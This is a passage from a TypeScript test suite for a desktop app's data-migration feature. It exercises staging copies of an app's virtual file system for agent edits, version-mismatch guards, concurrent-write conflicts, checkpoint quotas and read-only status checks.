          await window.scope.app.command({
            action: "vfs-apply",
            tabId: id,
            ops: [
              {
                op: "write",
                ref: "/freeform.md",
                bytes: new TextEncoder().encode("# Raw notes\n- item one"),
                parents: true,
              },
            ],
          });
        },
        { tabId, cardId },
      );

      const steps: Record<string, ChatStep[]> = {
        "migrate on copy": [
          { call: "vfs_read", input: { path: "/freeform.md" } },
          {
            call: "vfs_write",
            input: { path: "/structured/notes.json", content: '{"items":["item one"]}' },
          },
          { call: "vfs_delete", input: { path: "/freeform.md" } },
          { say: "Restructured on staging copy." },
        ],
      };
      await scriptChat(application, steps);

      // 1. Start staging copy via Console Files -> agent edits staging copy -> live VFS stays untouched!
      await appPane.getByRole("button", { name: "Console" }).click();
      await appPane.getByRole("tab", { name: "Files" }).click();
      await appPane.getByRole("button", { name: "Copy for agent" }).click();

      await appPane
        .locator('[data-testid="app-staging-banner"]')
        .waitFor({ state: "visible", timeout: 10_000 });
      await appPane
        .locator('[data-testid="console-staging-diff"]')
        .waitFor({ state: "visible", timeout: 10_000 });

      await chatTurn(chat, "migrate on copy");

      // Diff shows added + deleted files in staging copy.
      await expect
        .poll(() => appPane.locator('[data-testid="console-staging-diff"]').textContent(), {
          timeout: 10_000,
        })
        .toContain("/structured/notes.json");
      expect(await appPane.locator('[data-testid="console-staging-diff"]').textContent()).toContain(
        "/freeform.md",
      );

      // Live VFS in SQLite is COMPLETELY UNTOUCHED!
      const liveWhileStaging = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-snapshot", tabId: id }),
        tabId,
      );
      expect(liveWhileStaging.ok).toBe(true);
      if (liveWhileStaging.ok) {
        expect(liveWhileStaging.result.entries.map((e) => e.path)).toEqual(["/freeform.md"]);
      }

      // 2. Discard copy -> drops staging, live VFS remains untouched.
      await appPane
        .locator('[data-testid="console-staging-diff"]')
        .getByRole("button", { name: "Discard copy" })
        .click();
      await expect
        .poll(() => appPane.locator('[data-testid="app-staging-banner"]').count(), {
          timeout: 10_000,
        })
        .toBe(0);
      const liveAfterDiscard = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-snapshot", tabId: id }),
        tabId,
      );
      expect(liveAfterDiscard.ok).toBe(true);
      if (liveAfterDiscard.ok) {
        expect(liveAfterDiscard.result.entries.map((e) => e.path)).toEqual(["/freeform.md"]);
      }

      // 3. Start staging copy again, run agent turn, then click Apply migration copy!
      await appPane.getByRole("button", { name: "Copy for agent" }).click();
      await appPane
        .locator('[data-testid="console-staging-diff"]')
        .waitFor({ state: "visible", timeout: 10_000 });
      await chatTurn(chat, "migrate on copy");
      await expect
        .poll(() => appPane.locator('[data-testid="console-staging-diff"]').textContent(), {
          timeout: 10_000,
        })
        .toContain("/structured/notes.json");

      await appPane
        .locator('[data-testid="console-staging-diff"]')
        .getByRole("button", { name: "Apply migration copy" })
        .click();
      await expect
        .poll(() => appPane.locator('[data-testid="app-staging-banner"]').count(), {
          timeout: 10_000,
        })
        .toBe(0);

      // Live VFS now has the migrated files AND a paired rollback checkpoint was saved!
      const liveAfterApply = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-snapshot", tabId: id }),
        tabId,
      );
      expect(liveAfterApply.ok).toBe(true);
      if (liveAfterApply.ok) {
        expect(liveAfterApply.result.entries.map((e) => e.path)).toEqual([
          "/structured",
          "/structured/notes.json",
        ]);
      }
      const readStructured = await page.evaluate(
        (id) =>
          window.scope.app.command({
            action: "vfs-read",
            tabId: id,
            ref: "/structured/notes.json",
          }),
        tabId,
      );
      expect(readStructured.ok).toBe(true);
      if (readStructured.ok) {
        expect(decoder.decode(readStructured.result.bytes)).toBe('{"items":["item one"]}');
      }
      const finalStatus = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(finalStatus.checkpoints).toHaveLength(1);
      expect(finalStatus.checkpoints[0]!.label).toContain("agent copy migration");
    } finally {
      await application?.close();
      rmSync(fixture.directory, { recursive: true, force: true });
    }
  },
);

test("main-process VFS version guard, concurrent live write conflict checks, agent turn isolation, revert code, quota exclusion, checkpoint delete, and serialization", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrations-guards-"));
  const store = await ArtifactStore.open(dir);
  let capabilities: AppCapabilitiesService | undefined;
  let migrations: AppMigrationService | undefined;
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Guards App" });
    const otherTab = await store.createAppTab({ groupId: GROUP_ID, title: "Other Tab" });
    const cardId = APP_CARD_ID;
    const otherCardId = APP_CARD_ID;
    await store.appCapabilities.setGrant({ tabId: appTab.id, capability: "vfs", enabled: true });

    const chan = "00000000-0000-4000-8000-000000000999";
    const mainFrame: Record<string, unknown> = {
      frameTreeNodeId: 1,
      name: "",
      url: "scope://app/index.html",
      isDestroyed: () => false,
      frames: [] as unknown[],
    };
    mainFrame.frames = [
      {
        frameTreeNodeId: 2,
        name: appFrameName(appTab.id, chan),
        url: "about:srcdoc",
        isDestroyed: () => false,
        parent: mainFrame,
      },
    ];
    const fakeWindow = {
      isDestroyed: () => false,
      webContents: {
        isDestroyed: () => false,
        send: vi.fn(),
        on: vi.fn(),
        once: vi.fn(),
        removeListener: vi.fn(),
        mainFrame,
      },
    };
    const workspace = async () => ({
      version: 3 as const,
      groups: [{ id: GROUP_ID, owner: { kind: "workspace" as const, id: GROUP_ID } }],
      tabs: [appTab, otherTab],
      selected: appTab.id,
    });

    capabilities = new AppCapabilitiesService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      openExternal: async () => {},
    });
    await capabilities.registerFrame({ tabId: appTab.id, channel: chan, windowId: "main" });

    let executorHook: ((req: MigrationRunRequest) => Promise<MigrationRunOutcome>) | undefined;
    migrations = new AppMigrationService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      executor: {
        run: async (req) => {
          if (executorHook) return executorHook(req);
          return { ok: true };
        },
        close: () => {},
      },
    });

    // Seed v1 app code and live VFS file.
    const seedRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "seed-v1",
        target: { card: cardId },
        base: 0,
        label: "Seed v1",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(seedRes.ok).toBe(true);
    const metaId = seedRes.ok ? seedRes.refs.$m! : "";
    const screenId = seedRes.ok ? seedRes.refs.$s! : "";

    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/notes.json", bytes: encoder.encode('{"v":1}'), parents: true }],
      "person",
    );

    // Quick Nit 2: getStatus records matched code once and does not rewrite updated_at on repeated reads.
    const status1 = await migrations.getStatus(appTab.id);
    expect(status1.state).toBe("ready");
    expect(status1.canRevertToMatchedCode).toBe(true);
    const firstState = await store.appMigrations.readDataState(appTab.id);
    await new Promise((r) => setTimeout(r, 15));
    await migrations.getStatus(appTab.id);
    const secondState = await store.appMigrations.readDataState(appTab.id);
    expect(secondState.updatedAt).toBe(firstState.updatedAt);

    // App frame VFS works while ready.
    const readReady = await capabilities.invoke({
      tabId: appTab.id,
      channel: chan,
      capability: "vfs",
      method: "read",
      args: { ref: "/notes.json" },
    });
    expect(readReady.ok).toBe(true);

    // Bump code to dataVersion: 2 while live data stays at v1.
    const bumpRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "bump-v2",
        target: { card: cardId },
        base: 1,
        label: "Bump to v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          { op: "set", id: screenId, fields: { html: "<h1>v2</h1>" } },
          {
            op: "put",
            id: "$mig2",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpRes.ok).toBe(true);

    // Blocker 1: Main-process guard refuses app frame VFS calls while code/data versions disagree,
    // while person/Debug Console VFS calls remain allowed.
    const deniedWrite = await capabilities.invoke({
      tabId: appTab.id,
      channel: chan,
      capability: "vfs",
      method: "write",
      args: { ref: "/notes.json", bytes: encoder.encode("corrupted-by-v2") },
    });
    expect(deniedWrite.ok).toBe(false);
    if (!deniedWrite.ok && "denied" in deniedWrite) {
      expect(deniedWrite.denied).toBe(true);
      expect(deniedWrite.error).toContain("code expects data v2, while live data is at v1");
    }
    const personRead = await capabilities.personVfsRead({ tabId: appTab.id, ref: "/notes.json" });
    expect(personRead.ok).toBe(true);
    if (personRead.ok) {
      expect(decoder.decode(personRead.result.bytes)).toBe('{"v":1}');
    }

    // Blocker 4: revertToMatchedCode restores v1 code WITHOUT mutating live VFS data.
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/live-only.txt", bytes: encoder.encode("keep-me"), parents: true }],
      "person",
    );
    const reverted = await migrations.revertToMatchedCode(appTab.id);
    expect(reverted.ok).toBe(true);
    if (reverted.ok) {
      expect(reverted.dataVersion).toBe(1);
      expect(reverted.codeChanged).toBe(true);
    }
    const cardAfterRevert = await store.canvases.card(appTab.id, cardId);
    expect((cardAfterRevert?.content[screenId] as { html?: string })?.html).toBe("<h1>v1</h1>");
    const liveFileAfterRevert = await store.appVfs.read(appTab.id, "/live-only.txt");
    expect(decoder.decode(liveFileAfterRevert.bytes)).toBe("keep-me");

    // Re-bump to v2 for Blocker 2, 3, and Should Fix 7 checks.
    const rebumpRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "rebump-v2",
        target: { card: cardId },
        base: cardAfterRevert!.version,
        label: "Re-bump to v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          { op: "set", id: screenId, fields: { html: "<h1>v2</h1>" } },
          {
            op: "put",
            id: "$mig2b",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(rebumpRes.ok).toBe(true);

    // Blocker 2 (staging): live VFS write after startStagingCopy causes applyStagingCopy to fail cleanly.
    const staged = await migrations.startStagingCopy(appTab.id);
    expect(staged.ok).toBe(true);
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/notes.json", bytes: encoder.encode('{"v":1,"newer":true}') }],
      "person",
    );
    const staleApply = await migrations.applyStagingCopy(appTab.id);
    expect(staleApply.ok).toBe(false);
    if (!staleApply.ok) {
      expect(staleApply.error).toMatch(/Live app files changed/i);
    }
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/notes.json")).bytes)).toBe(
      '{"v":1,"newer":true}',
    );

    // Blocker 3: Active agent turn blocks discard/apply/start/run/restore/revert AND mid-turn staging
    // disappearance makes vfs_* tools fail instead of writing to live VFS.
    let currentTurnId: string | undefined = "turn-staging-1";
    migrations.setAgentTurn({ tabId: appTab.id, active: true, causeId: currentTurnId });
    for (const blocked of [
      await migrations.discardStagingCopy(appTab.id),
      await migrations.applyStagingCopy(appTab.id),
      await migrations.startStagingCopy(appTab.id),
      await migrations.runMigration(appTab.id, { dryRun: false }),
      await migrations.restoreCheckpoint(appTab.id, 1),
      await migrations.revertToMatchedCode(appTab.id),
    ]) {
      expect(blocked.ok).toBe(false);
      if (!blocked.ok) expect(blocked.error).toContain("agent turn is running");
    }

    const vfsTools = buildAppVfsAgentTools({
      artifacts: store,
      tabId: appTab.id,
      harness: "claude",
      getTurnId: () => currentTurnId,
      resolveVfsBackend: (id, turnId) => migrations!.resolveAgentVfsBackend(id, turnId),
    });
    const vfsWrite = vfsTools.find((t) => t.name === "vfs_write")!;
    const okStagedWrite = await vfsWrite.call({ path: "/staged-only.txt", content: "in-staging" });
    expect(okStagedWrite.ok).toBe(true);

    // Simulate staging disappearing unexpectedly mid-turn (e.g. volume dropped externally).
    await store.appVfs.deleteVolume(appTab.id, STAGING_VOLUME_ID);
    const mustFailWrite = await vfsWrite.call({
      path: "/must-not-hit-live.txt",
      content: "should-fail",
    });
    expect(mustFailWrite.ok).toBe(false);
    expect(mustFailWrite.text).toMatch(/Refusing to fall back to live app files/i);
    const liveEntriesAfterMidTurnDrop = (await store.appVfs.snapshot(appTab.id)).entries.map(
      (e) => e.path,
    );
    expect(liveEntriesAfterMidTurnDrop).not.toContain("/must-not-hit-live.txt");
    expect(liveEntriesAfterMidTurnDrop).not.toContain("/staged-only.txt");
    migrations.setAgentTurn({ tabId: appTab.id, active: false });

    // Blocker 2 (deterministic run) + Should Fix 7 (activeMigrations serialization):
    // While runMigration is in flight, concurrent mutating calls fail immediately AND a live VFS
    // write during the run causes atomic swap to reject with conflict.
    let releaseRun!: () => void;
    let enteredRun!: () => void;
    const enteredPromise = new Promise<void>((r) => {
      enteredRun = r;
    });
    const releasePromise = new Promise<void>((r) => {
      releaseRun = r;
    });
    executorHook = async (req) => {
      enteredRun();
      await releasePromise;
      await req.callVfs(req.migrateVolumeId, "write", {
        ref: "/v2.txt",
        bytes: encoder.encode("v2"),
        parents: true,
      });
      return { ok: true };
    };

    const inFlight = migrations.runMigration(appTab.id, { dryRun: false });
    await enteredPromise;

    for (const concurrent of [
      await migrations.runMigration(appTab.id, { dryRun: true }),
      await migrations.startStagingCopy(appTab.id),
      await migrations.applyStagingCopy(appTab.id),
      await migrations.discardStagingCopy(appTab.id),
      await migrations.restoreCheckpoint(appTab.id, 1),
      await migrations.revertToMatchedCode(appTab.id),
      await migrations.deleteCheckpoint(appTab.id, 1),
    ]) {
      expect(concurrent.ok).toBe(false);
      if (!concurrent.ok) expect(concurrent.error).toContain("already running");
    }

    // Mutate live VFS while deterministic run is in flight -> swap must reject!
    await store.appVfs.apply(
      appTab.id,
      [
        {
          op: "write",
          ref: "/concurrent-live.txt",
          bytes: encoder.encode("preserve-me"),
          parents: true,
        },
      ],
      "person",
    );
    releaseRun();
    const conflictedRun = await inFlight;
    expect(conflictedRun.ok).toBe(false);
    if (!conflictedRun.ok) {
      expect(conflictedRun.phase).toBe("swap");
      expect(conflictedRun.error).toMatch(/Live app files changed/i);
    }
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/concurrent-live.txt")).bytes)).toBe(
      "preserve-me",
    );

    // Now run migration cleanly without concurrent live writes -> succeeds and creates checkpoint!
    executorHook = undefined;
    const appliedRun = await migrations.runMigration(appTab.id, { dryRun: false });
    expect(appliedRun.ok).toBe(true);
    const cpId = appliedRun.ok && "checkpoint" in appliedRun ? appliedRun.checkpoint.id : 0;
    expect(cpId).toBeGreaterThan(0);

    // Quick Nit 1: canvas_ids cross-tab protection refuses restoring a checkpoint whose record ID
    // belongs to another tab.
    const otherSeed = await store.canvases.change(
      {
        tabId: otherTab.id,
        requestId: "other-seed",
        target: { card: otherCardId },
        base: 0,
        label: "Seed other",
        ops: [{ op: "put", id: "$om", value: { type: "meta", api: 1, dataVersion: 1 } }],
      },
      "person",
    );
    expect(otherSeed.ok).toBe(true);
    const otherRecordId = otherSeed.ok ? otherSeed.refs.$om! : "";
    execDbFile(
      store.filename,
      "UPDATE app_checkpoints SET code_content = ? WHERE id = ?",
      JSON.stringify({
        [otherRecordId]: { type: "meta", api: 1, dataVersion: 1 },
        [screenId]: { type: "screen", name: "home", order: "a", html: "<h1>bad</h1>" },
      }),
      cpId,
    );
    const crossTabRestore = await migrations.restoreCheckpoint(appTab.id, cpId);
    expect(crossTabRestore.ok).toBe(false);
    if (!crossTabRestore.ok) {
      expect(crossTabRestore.error).toContain("belongs to another tab");
    }

    // Blocker 5 (deleteCheckpoint): deleting the checkpoint removes it and frees unique chunks.
    const delRes = await migrations.deleteCheckpoint(appTab.id, cpId);
    expect(delRes.ok).toBe(true);
    if (delRes.ok) {
      expect(delRes.deletedId).toBe(cpId);
      expect(delRes.status.checkpoints).toHaveLength(0);
    }

    // Blocker 4 (absent last_matched_code_content): returns canRevertToMatchedCode: false and fails cleanly.
    const cardBeforeV3 = await store.canvases.card(appTab.id, cardId);
    const bumpV3 = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "bump-v3-no-matched",
        target: { card: cardId },
        base: cardBeforeV3!.version,
        label: "Bump to v3",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 3 } },
          {
            op: "put",
            id: "$mig3",
            value: {
              type: "migration",
              targetVersion: 3,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpV3.ok).toBe(true);
    execDbFile(
      store.filename,
      "UPDATE app_data_state SET last_matched_code_content = NULL WHERE tab_id = ?",
      appTab.id,
    );
    const statusNoMatched = await migrations.getStatus(appTab.id);
    expect(statusNoMatched.state).toBe("migration-needed");
    expect(statusNoMatched.canRevertToMatchedCode).toBe(false);
    const revertMissing = await migrations.revertToMatchedCode(appTab.id);
    expect(revertMissing.ok).toBe(false);
    if (!revertMissing.ok) {
      expect(revertMissing.error).toContain("No saved code revision");
    }
  } finally {
    migrations?.dispose();
    capabilities?.dispose();
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Blocker 5: checkpoint-only content is excluded from the live VFS quota and freed when checkpoint is deleted", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrations-quota-"));
  const store = await ArtifactStore.open(dir);
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Quota App" });
    // Use a 100 KiB live quota to simulate the 128 MiB quota with 70 MiB files quickly.
    const database = (
      store.appVfs as unknown as { database: ConstructorParameters<typeof AppVfsStore>[0] }
    ).database;
    const smallQuotaVfs = new AppVfsStore(database, {
      maxAppBytes: 100 * 1024,
    });
    const smallQuotaMigrations = new AppMigrationStore(database, smallQuotaVfs, store.canvases);

    // 1. Write a 70 KiB file into live VFS.
    const v1Payload = new Uint8Array(70 * 1024).fill(1);
    await smallQuotaVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/data.bin", bytes: v1Payload, parents: true }],
      "app",
    );

    // 2. Migrate to a different 70 KiB file: app_vfs_contents now holds 140 KiB total
    //    (70 KiB checkpoint-only + 70 KiB live).
    const v2Payload = new Uint8Array(70 * 1024).fill(2);
    const cloned = await smallQuotaMigrations.cloneLiveToVolume(appTab.id, "migrate:quota-test");
    await smallQuotaVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/data.bin", bytes: v2Payload, parents: true }],
      "person",
      "migrate:quota-test",
    );
    const swapped = await smallQuotaMigrations.commitVolumeWithCheckpoint({
      tabId: appTab.id,
      sourceVolumeId: "migrate:quota-test",
      expectedDataVersion: cloned.dataVersion,
      expectedVfsSeq: cloned.vfsSeq,
      targetDataVersion: 2,
      label: "70 KiB migration",
    });
    expect(swapped.checkpoint.totalBytes).toBe(70 * 1024);

    // Checkpoint volume is read-only.
    await expect(
      smallQuotaVfs.apply(
        appTab.id,
        [{ op: "write", ref: "/bad.bin", bytes: new Uint8Array([1]) }],
        "person",
        checkpointVolumeId(swapped.checkpoint.id),
      ),
    ).rejects.toThrow(/read-only/i);

    // 3. Subsequent live write of 20 KiB MUST succeed (90 KiB live <= 100 KiB quota) even though
    //    total app_vfs_contents (including checkpoint-only) is 160 KiB!
    const extraPayload = new Uint8Array(20 * 1024).fill(3);
    await smallQuotaVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/extra.bin", bytes: extraPayload, parents: true }],
      "app",
    );

    // 4. Overwriting live /data.bin with another 70 KiB file MUST ALSO succeed.
    const v2Updated = new Uint8Array(70 * 1024).fill(4);
    await smallQuotaVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/data.bin", bytes: v2Updated }],
      "app",
    );

    // 5. Exceeding the LIVE 100 KiB quota (90 KiB + 20 KiB = 110 KiB) MUST still fail with FileTooLarge.
    await expect(
      smallQuotaVfs.apply(
        appTab.id,
        [{ op: "write", ref: "/too-much.bin", bytes: new Uint8Array(20 * 1024).fill(5) }],
        "app",
      ),
    ).rejects.toThrow(/storage limit/i);

    // 6. Deleting the checkpoint immediately garbage-collects the 70 KiB v1 checkpoint-only content!
    const countContents = () =>
      queryDbFile<{ n: number }>(
        store.filename,
        "SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ?",
        appTab.id,
      )[0]!.n;
    expect(countContents()).toBe(3); // v1 checkpoint + v2Updated live + extra live
    const deleted = await smallQuotaMigrations.deleteCheckpoint({
      tabId: appTab.id,
      checkpointId: swapped.checkpoint.id,
    });
    expect(deleted.ok).toBe(true);
    expect(countContents()).toBe(2); // v1 checkpoint content reclaimed!
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test(
  "real Electron: hung smoke-boot (unanswered prototype:settle) fails instead of swapping into live",
  { timeout: 90_000 },
  async () => {
    const fixture = await desktopFixture({
      hideInitialPrompts: true,
      env: { SCOPE_TEST_MIGRATION_TIMEOUT_MS: "3500" },
    });
    let application: ElectronApplication | undefined;
    try {
      application = await fixture.launch();
      const page = await application.firstWindow();
      await page.getByRole("heading", { name: "Things your agents leave for you" }).waitFor();

      const { tabId, cardId } = await openNewApp(page, "Hung Smoke Boot");
      await page.evaluate(
        async ({ tabId: id, cardId: cid }) => {
          await window.scope.app.command({
            action: "capabilities-set",
            tabId: id,
            capability: "vfs",
            enabled: true,
          });
          await window.scope.app.command({
            action: "vfs-apply",
            tabId: id,
            ops: [
              {
                op: "write",
                ref: "/state.txt",
                bytes: new TextEncoder().encode("v1-live-safe"),
                parents: true,
              },
            ],
          });
          const seedRes = await window.scope.canvasChange({
            tabId: id,
            requestId: "seed-hung-smoke",
            target: { card: cid },
            base: 0,
            label: "Seed hung smoke app",
            ops: [
              {
                op: "put",
                id: "$m",
                value: { type: "meta", api: 1, dataVersion: 2, capabilities: ["vfs"] },
              },
              {
                op: "put",
                id: "$s",
                value: { type: "screen", name: "home", order: "a", html: '<div id="out">v2</div>' },
              },
              {
                op: "put",
                id: "$js",
                value: {
                  type: "script",
                  name: "main",
                  order: "a",
                  js: `window.setTimeout = () => 0;
                  window.requestAnimationFrame = () => 0;`,
                },
              },
              {
                op: "put",
                id: "$mig2",
                value: {
                  type: "migration",
                  targetVersion: 2,
                  js: `export async function migrate(vfs) {
                    await vfs.writeText("/state.txt", "v2-migrated");
                  }`,
                },
              },
            ],
          });
          if (!seedRes.ok) throw new Error(`Seed failed: ${JSON.stringify(seedRes)}`);
        },
        { tabId, cardId },
      );

      const result = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-run", tabId: id, dryRun: false }),
        tabId,
      );
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.phase).toBe("smoke-boot");
        expect(result.error).toMatch(/prototype:settle timed out/i);
      }

      // Live VFS and host data_version MUST remain untouched at v1.
      const liveRead = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-read", tabId: id, ref: "/state.txt" }),
        tabId,
      );
      expect(liveRead.ok).toBe(true);
      if (liveRead.ok) {
        expect(decoder.decode(liveRead.result.bytes)).toBe("v1-live-safe");
      }
      const status = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(status.hostDataVersion).toBe(1);
      expect(status.state).toBe("migration-needed");
    } finally {
      await application?.close();
      rmSync(fixture.directory, { recursive: true, force: true });
    }
  },
);

test("getStatus is strictly read-only, code commits record matched code atomically, and startup backfill populates legacy rows", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrations-readonly-"));
  let store = await ArtifactStore.open(dir);
  let migrations: AppMigrationService | undefined;
  let capabilities: AppCapabilitiesService | undefined;
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Readonly Status App" });
    const mismatchTab = await store.createAppTab({ groupId: GROUP_ID, title: "Mismatch App" });
    const cardId = APP_CARD_ID;
    const mismatchCardId = APP_CARD_ID;
    const dbPath = store.filename;

    // 1. Committing matching v1 app code atomically updates app_data_state.last_matched_code_content
    //    WITHOUT ever calling getStatus().
    const seedRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "seed-atomic-v1",
        target: { card: cardId },
        base: 0,
        label: "Seed atomic v1",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>atomic-v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(seedRes.ok).toBe(true);
    const metaId = seedRes.ok ? seedRes.refs.$m! : "";
    const screenId = seedRes.ok ? seedRes.refs.$s! : "";

    const [afterSeed] = queryDbFile<{
      data_version: number;
      last_matched_code_version: number | null;
      last_matched_code_content: string | null;
      updated_at: number;
    }>(
      dbPath,
      "SELECT data_version, last_matched_code_version, last_matched_code_content, updated_at FROM app_data_state WHERE tab_id = ?",
      appTab.id,
    );
    expect(afterSeed?.data_version).toBe(1);
    expect(afterSeed?.last_matched_code_version).toBe(1);
    expect(afterSeed?.last_matched_code_content).toContain("atomic-v1");

    // 2. Clear last_matched_code_content on a matching v1 app and install write-forbidding triggers
    //    to prove getStatus() performs ZERO database writes even when matched code is missing.
    execDbFile(
      dbPath,
      "UPDATE app_data_state SET last_matched_code_content = NULL, last_matched_code_version = NULL, updated_at = 1000 WHERE tab_id = ?",
      appTab.id,
    );

    const workspace = async () => ({
      version: 3 as const,
      groups: [{ id: GROUP_ID, owner: { kind: "workspace" as const, id: GROUP_ID } }],
      tabs: [appTab, mismatchTab],
      selected: appTab.id,
    });
    const agentTurns = new AppAgentTurnTracker();
    const fakeWindow = {
      isDestroyed: () => false,
      webContents: {
        isDestroyed: () => false,
        send: vi.fn(),
        on: vi.fn(),
        once: vi.fn(),
        removeListener: vi.fn(),
        mainFrame: {
          frameTreeNodeId: 1,
          name: "",
          url: "scope://app/index.html",
          isDestroyed: () => false,
          frames: [],
        },
      },
    };
    capabilities = new AppCapabilitiesService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      agentTurns,
      openExternal: async () => {},
    });
    migrations = new AppMigrationService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      agentTurns,
      executor: {
        run: async () => ({ ok: true }),
        close: () => {},
      },
    });

    const guardDb = new DatabaseSync(dbPath);
    try {
      guardDb.exec(`
        CREATE TRIGGER forbid_ads_insert BEFORE INSERT ON app_data_state BEGIN SELECT RAISE(ABORT, 'read-only violation'); END;
        CREATE TRIGGER forbid_ads_update BEFORE UPDATE ON app_data_state BEGIN SELECT RAISE(ABORT, 'read-only violation'); END;
        CREATE TRIGGER forbid_ads_delete BEFORE DELETE ON app_data_state BEGIN SELECT RAISE(ABORT, 'read-only violation'); END;
      `);
    } finally {
      guardDb.close();
    }

    try {
      const status = await migrations.getStatus(appTab.id);
      expect(status.state).toBe("ready");
      expect(status.canRevertToMatchedCode).toBe(false);
    } finally {
      const cleanupDb = new DatabaseSync(dbPath);
      try {
        cleanupDb.exec(`
          DROP TRIGGER IF EXISTS forbid_ads_insert;
          DROP TRIGGER IF EXISTS forbid_ads_update;
          DROP TRIGGER IF EXISTS forbid_ads_delete;
        `);
      } finally {
        cleanupDb.close();
      }
    }

    const [afterGetStatus] = queryDbFile<{
      last_matched_code_content: string | null;
      updated_at: number;
    }>(
      dbPath,
      "SELECT last_matched_code_content, updated_at FROM app_data_state WHERE tab_id = ?",
      appTab.id,
    );
    expect(afterGetStatus?.last_matched_code_content).toBeNull();
    expect(afterGetStatus?.updated_at).toBe(1000);

    // Also verify shared AppAgentTurnTracker updates both services via a single call without fan-out.
    agentTurns.set({
      tabId: appTab.id,
      active: true,
      causeId: "shared-turn-1",
      actor: "agent:codex",
    });
    const blockedBySharedTurn = await migrations.startStagingCopy(appTab.id);
    expect(blockedBySharedTurn.ok).toBe(false);
    if (!blockedBySharedTurn.ok) {
      expect(blockedBySharedTurn.error).toContain("agent turn is running");
    }
    expect(agentTurns.get(appTab.id)?.actor).toBe("agent:codex");
    agentTurns.set({ tabId: appTab.id, active: false });
    expect(agentTurns.has(appTab.id)).toBe(false);

    // 3. Seed mismatchTab with v2 code while its live data_version stays at 1 and NULL matched code.
    const mismatchSeed = await store.canvases.change(
      {
        tabId: mismatchTab.id,
        requestId: "seed-mismatch-v2",
        target: { card: mismatchCardId },
        base: 0,
        label: "Seed mismatch v2",
        ops: [
          { op: "put", id: "$m", value: { type: "meta", api: 1, dataVersion: 2 } },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v2</h1>" },
          },
          {
            op: "put",
            id: "$mig2",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(mismatchSeed.ok).toBe(true);
    execDbFile(
      dbPath,
      "UPDATE app_data_state SET last_matched_code_content = NULL, last_matched_code_version = NULL WHERE tab_id = ?",
      mismatchTab.id,
    );

    // 3b. Also create a trashed app tab with NULL matched code, a stale non-NULL matched code tab,
    //     and a tab with corrupt card JSON so startup backfill handles all three safely.
    const trashedTab = await store.createAppTab({ groupId: GROUP_ID, title: "Trashed Legacy App" });
    const trashedCardId = APP_CARD_ID;
    const trashedSeed = await store.canvases.change(
      {
        tabId: trashedTab.id,
        requestId: "trashed-seed-v1",
        target: { card: trashedCardId },
        base: 0,
        label: "Seed trashed v1",
        ops: [
          { op: "put", id: "$mt", value: { type: "meta", api: 1, dataVersion: 1 } },
          {
            op: "put",
            id: "$st",
            value: { type: "screen", name: "home", order: "a", html: "<h1>trashed-v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(trashedSeed.ok).toBe(true);
    await store.trashTab(trashedTab.id);
    execDbFile(
      dbPath,
      "UPDATE app_data_state SET last_matched_code_content = NULL, last_matched_code_version = NULL WHERE tab_id = ?",
      trashedTab.id,
    );

    const staleTab = await store.createAppTab({ groupId: GROUP_ID, title: "Stale Legacy App" });
    const staleCardId = APP_CARD_ID;
